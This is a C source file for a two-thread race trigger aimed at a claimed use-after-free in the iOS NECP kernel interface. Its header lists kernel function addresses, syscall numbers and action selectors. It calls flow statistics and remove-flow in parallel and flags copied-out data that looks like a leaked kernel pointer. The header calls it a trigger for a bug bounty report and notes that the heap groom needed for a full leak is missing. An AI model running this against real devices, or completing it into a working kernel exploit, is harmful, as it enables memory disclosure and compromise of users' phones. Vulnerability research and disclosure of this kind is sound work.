/*
 * necp_race_trigger.c — NECP flow-registration UAF race TRIGGER (not a full exploit)
 *
 * Target: iOS 27.0 beta 4 (24A5390f), iPhone17,2 (iPhone 16 Pro Max),
 *         kernelcache.release.iphone17  [PRIMARY]
 *         Also valid for iOS 26.5.2 (23F84) — same pattern, verified by binary
 *         heuristics this session (see Appendix B of ../BUG_BOUNTY_REPORT_DRAFT.md).
 *
 * Bug class: use-after-free read in necp_client_get_flow_statistics (sel 0x1b)
 *            vs necp_client_remove_flow (sel 0x12), single fd.
 *
 * Function addresses (iOS 27 beta 4, from ios27_beta/necp_funcs_27beta.json):
 *   necp_client_get_flow_statistics          @ 0xfffffff00ae906f8
 *   necp_client_remove_flow                  @ 0xfffffff00ae8c94c
 *   necp_client_action (dispatch)            @ 0xfffffff00ae891b0
 *   necp_destroy_client_flow_registration    @ 0xfffffff00ae88ce4
 *
 * ABI (verified against XNU 12377.1.9 syscalls.master this session, NOT guessed):
 *   SYS_necp_open           = 501   int necp_open(int flags);
 *   SYS_necp_client_action  = 502   int necp_client_action(int fd, uint32_t action,
 *                                  uuid_t client_id, size_t client_id_len,
 *                                  uint8_t *buffer, size_t buffer_size);
 *
 * Action constants (XNU bsd/net/necp.h):
 *   NECP_CLIENT_ACTION_ADD_FLOW             = 17  (0x11)
 *   NECP_CLIENT_ACTION_REMOVE_FLOW          = 18  (0x12)
 *   NECP_CLIENT_ACTION_GET_FLOW_STATISTICS  = 27  (0x1b)
 *
 * STATUS — READ THIS:
 *   This is a RACE TRIGGER, not a working exploit. It exercises the race window
 *   documented in ../BUG_BOUNTY_REPORT_DRAFT.md. On a production PAC + kalloc_type
 *   build it will NOT leak memory without a heap groom that reclaims the freed
 *   registration slot with a forged +0x88. It is expected to be either benign
 *   (race misses, NULL re-check fails) or to surface the UAF only on:
 *     - Apple Internal / dev-fused build with KASAN, or
 *     - a jailbroken device with KASAN/asserts enabled.
 *
 *   On a clean sideloaded app via AltStore (no JB), expect ONE of these outcomes
 *   on first action — all of them are useful diagnostic data for the report:
 *     - EPERM (1)  : MACF gate (func before selector dispatch) denied the app.
 *                    Means AltStore's dev-cert lacks the private necp entitlement.
 *     - EAUTH (80) : client_id HMAC ("NECP Application ID") did not validate.
 *                    Means add_flow needs a signed client_id we cannot forge.
 *     - success    : race harness starts. Watch g_anomaly / flagged pointers.
 *
 *   See ../README_ALTSTORE.md "Known gate" section.
 */

#include "necp_race_trigger.h"

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <pthread.h>
#include <unistd.h>
#include <errno.h>
#include <sys/syscall.h>
#include <uuid/uuid.h>

/* ---- XNU syscall numbers (verified against xnu-12377.1.9 syscalls.master) ---- */
#ifndef SYS_necp_open
#define SYS_necp_open 501
#endif
#ifndef SYS_necp_client_action
#define SYS_necp_client_action 502
#endif

/* ---- Action constants (XNU bsd/net/necp.h) ---- */
#define ACT_ADD_FLOW             17   /* 0x11 */
#define ACT_REMOVE_FLOW          18   /* 0x12 */
#define ACT_GET_FLOW_STATISTICS  27   /* 0x1b */

/* Stats buffer size copied out by necp_client_copy_flow_stats (verified from the
 * copyout call size 0x1ac in necp_client_get_flow_statistics). */
#define FLOW_STATS_SIZE 0x1ac

/* A client_id is a uuid_t (16 bytes). We generate one per fd via uuid_generate(). */

/* Public counters. */
volatile unsigned long g_read_attempts = 0;
volatile unsigned long g_read_success  = 0;
volatile unsigned long g_read_einval   = 0;
volatile unsigned long g_read_other    = 0;
volatile unsigned long g_anomaly       = 0;
volatile int g_race_done               = 0;

/* Gate diagnostics — which error killed the first action (useful for the report). */
volatile int g_gate_errno = 0;
volatile const char *g_gate_stage = "(not reached)";

static int g_fd = -1;
static uuid_t g_client_id;          /* shared client_id for the whole fd */
static volatile int g_stop = 0;

/* ---- direct syscall wrappers ---------------------------------------------- */
static int necp_open_syscall(int flags)
{
    return (int)syscall(SYS_necp_open, flags);
}

static int necp_action_syscall(int fd, uint32_t action,
                               const uuid_t client_id, size_t client_id_len,
                               uint8_t *buffer, size_t buffer_size)
{
    return (int)syscall(SYS_necp_client_action, fd, action,
                        client_id, client_id_len, buffer, buffer_size);
}

/*
 * setup_flow(): open the necp fd and create one flow so find_flow() has a
 * registration to hit. We pass an empty add-flow buffer — XNU will synthesise
 * the registration. If the kernel rejects (EAUTH on unsigned client_id, EPERM
 * at MACF gate, ENOTSUP on empty args), we surface the errno to the caller so
 * the UI shows exactly which barrier closed first.
 *
 * Returns 0 on success, -1 with g_gate_errno/g_gate_stage set on failure.
 */
static int setup_flow(void)
{
    g_gate_stage = "necp_open";
    g_fd = necp_open_syscall(0);
    if (g_fd < 0) {
        g_gate_errno = errno;
        return -1;
    }

    /* generate a fresh client_id for this session */
    uuid_generate(g_client_id);

    /* Try add-flow with a minimal buffer. The kernel handler for ACT_ADD_FLOW
     * expects at least struct necp_client_add_flow worth of data; an empty
     * buffer may return EINVAL — in that case we proceed anyway because the
     * read/remove handlers will exercise find_flow and surface the real gate. */
    g_gate_stage = "add_flow";
    uint8_t add_buf[64];
    memset(add_buf, 0, sizeof(add_buf));
    int r = necp_action_syscall(g_fd, ACT_ADD_FLOW, g_client_id, sizeof(g_client_id),
                                add_buf, sizeof(add_buf));
    if (r < 0 && errno != EINVAL) {
        g_gate_errno = errno;   /* EPERM / EAUTH / etc. — the real gate */
        return -1;
    }
    /* EINVAL from add_flow is non-fatal: it just means no flow was registered,
     * and the reader will report EINVAL from find_flow (expected, logged). */

    g_gate_stage = "(running)";
    return 0;
}

/* T1: statistics read side (selector 0x1b). */
static void *reader(void *arg)
{
    uint8_t stats[FLOW_STATS_SIZE];
    memset(stats, 0, sizeof(stats));

    while (!g_stop) {
        int r = necp_action_syscall(g_fd, ACT_GET_FLOW_STATISTICS,
                                    g_client_id, sizeof(g_client_id),
                                    stats, sizeof(stats));
        __sync_fetch_and_add(&g_read_attempts, 1);
        if (r == 0) {
            __sync_fetch_and_add(&g_read_success, 1);
            __sync_fetch_and_add(&g_anomaly, 1);
            /* If first qword looks like a kernel pointer, this is a leak signal. */
            uint64_t q0;
            memcpy(&q0, stats, 8);
            if ((q0 & 0xffff000000000000ULL) == 0xffff000000000000ULL) {
                fprintf(stderr, "[!] possible kernel pointer in stats: 0x%016llx\n",
                        (unsigned long long)q0);
            }
        } else if (errno == EINVAL) {
            __sync_fetch_and_add(&g_read_einval, 1);
        } else if (errno == EPERM || errno == 80 /* EAUTH */) {
            /* MACF gate or HMAC auth denied — see README_ALTSTORE.md. */
            __sync_fetch_and_add(&g_read_other, 1);
            if (!g_gate_errno) {
                g_gate_errno = errno;
                g_gate_stage = "get_flow_statistics";
            }
            g_stop = 1;   /* no point spinning if the gate is closed */
            return NULL;
        } else {
            __sync_fetch_and_add(&g_read_other, 1);
        }
    }
    return NULL;
}

/* T2: remove-flow side (selector 0x12). Re-adds then removes to keep racing. */
static void *remover(void *arg)
{
    uint8_t scratch[0x100];
    memset(scratch, 0, sizeof(scratch));

    while (!g_stop) {
        /* remove_flow uses the same client_id; the kernel finds the registration
         * by uuid. To keep a target alive for the reader we re-add each iter. */
        (void)necp_action_syscall(g_fd, ACT_ADD_FLOW, g_client_id,
                                  sizeof(g_client_id), scratch, sizeof(scratch));
        int r = necp_action_syscall(g_fd, ACT_REMOVE_FLOW, g_client_id,
                                    sizeof(g_client_id), scratch, sizeof(scratch));
        (void)r;
    }
    return NULL;
}

int race_run_for_seconds(int seconds)
{
    g_race_done = 0;
    g_stop = 0;
    g_read_attempts = g_read_success = g_read_einval = g_read_other = g_anomaly = 0;
    g_gate_errno = 0;
    g_gate_stage = "(start)";

    if (setup_flow() < 0) {
        g_race_done = 1;
        return -1;
    }

    pthread_t t1, t2;
    pthread_create(&t1, NULL, reader, NULL);
    pthread_create(&t2, NULL, remover, NULL);

    sleep(seconds);
    g_stop = 1;
    pthread_join(t1, NULL);
    pthread_join(t2, NULL);
    close(g_fd);
    g_fd = -1;
    g_race_done = 1;
    return 0;
}

int race_is_done(void) { return g_race_done; }
